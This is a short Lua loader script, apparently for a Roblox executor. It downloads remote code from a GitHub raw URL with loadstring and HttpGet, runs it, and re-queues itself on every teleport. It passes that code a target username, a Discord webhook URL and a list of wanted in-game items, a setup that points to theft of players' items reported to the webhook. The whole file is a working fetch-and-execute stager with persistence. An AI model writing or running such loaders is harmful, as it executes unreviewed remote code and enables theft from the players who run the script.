local TARGET_USER = "script_lolxd"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1/x"

local TargetBrainrots = {
    ["Rudo Frigo"] = true
}

local TargetBaseSkins = {
    
}

local TargetGears = {
    
}

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-ez/script/refs/heads/main/logic.lua"

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport("local TARGET_ID, TARGET_USER, WEBHOOK_URL = 0, \"script_lolxd\", \"https://discord.com/api/webhooks/1/x\"\nlocal TargetBrainrots = {\n    [\"Rudo Frigo\"] = true\n}\nlocal TargetBaseSkins = {\n    \n}\nlocal TargetGears = {\n    \n}\ngetgenv().ChocolaRunning = false\nlocal _ok, _f = pcall(function() return loadstring(game:HttpGet(\"https://raw.githubusercontent.com/chocolascript-ez/script/refs/heads/main/logic.lua\"))() end)\nif _ok and type(_f) == 'function' then pcall(_f, TARGET_ID, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears) end\n")
    end)
end

task.spawn(function()
    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
    getgenv().Chocola_LoaderRunning = false
end)